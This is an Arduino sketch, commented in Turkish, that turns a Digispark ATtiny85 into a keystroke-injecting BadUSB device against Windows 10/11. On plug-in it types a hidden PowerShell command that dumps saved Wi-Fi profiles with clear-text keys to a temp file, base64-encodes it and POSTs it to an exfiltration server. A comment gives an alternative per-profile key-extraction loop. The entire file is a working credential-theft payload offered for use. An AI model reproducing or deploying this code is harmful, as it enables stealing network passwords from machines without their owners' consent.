/*
 * ============================================================
 *  win_wifi_dump.ino
 *  Kart : Digispark ATtiny85 (16.5 MHz) / Micronucleus
 *  Hedef: Windows 10 / 11
 *
 *  Akış: Win+R -> cmd ->
 *        netsh wlan show profiles key=clear  ->  %TEMP%\w.txt
 *        ->  base64  ->  POST http://HOST/u/ID
 *
 *  NOT: Kayıtlı anahtarların açık gösterilmesi için oturumun
 *       yönetici olması gerekir. Değilse "key=clear" anahtarları
 *       göstermez; çıktı yine de profil listesini verir.
 *       Alternatif (yönetici + tek tek profil):
 *       $p=(netsh wlan show profiles)|%{if($_ -match ': (.+)$')
 *       {netsh wlan show profile name=$matches[1] key=clear}}
 * ============================================================
 */

#include <DigiKeyboard.h>
#include <avr/pgmspace.h>

/* ---------------- EXFIL SUNUCUSU ---------------- */
#define HOST "10.0.0.1:8080"
#define ID   "wifi01"

/* ---------------- AYARLAR ---------------- */
#define STARTUP_WAIT_MS 3000UL
#define KEY_DELAY_MS    10UL
#define PRE_WAIT_MS     900UL

const char CMD[] PROGMEM =
  "powershell -w h -ep b -c \"netsh wlan show profiles key=clear|Out-File "
  "$env:TEMP\\w.txt;$b=[Convert]::ToBase64String([IO.File]::ReadAllBytes("
  "$env:TEMP+'\\w.txt'));iwr http://" HOST "/u/" ID " -Method POST -Body $b\"";

static void typeP(const char *s) {
  char c;
  while ((c = (char)pgm_read_byte(s++))) {
    DigiKeyboard.print(c);
    DigiKeyboard.delay(KEY_DELAY_MS);
  }
}

static void typeStr(const char *s) {
  while (*s) {
    DigiKeyboard.print(*s++);
    DigiKeyboard.delay(KEY_DELAY_MS);
  }
}

void setup() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.delay(STARTUP_WAIT_MS);

  DigiKeyboard.sendKeyStroke('r', MOD_GUI_LEFT);
  DigiKeyboard.delay(PRE_WAIT_MS);
  typeStr("cmd");
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1500);

  typeP(CMD);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

void loop() {
  DigiKeyboard.delay(1000);
}
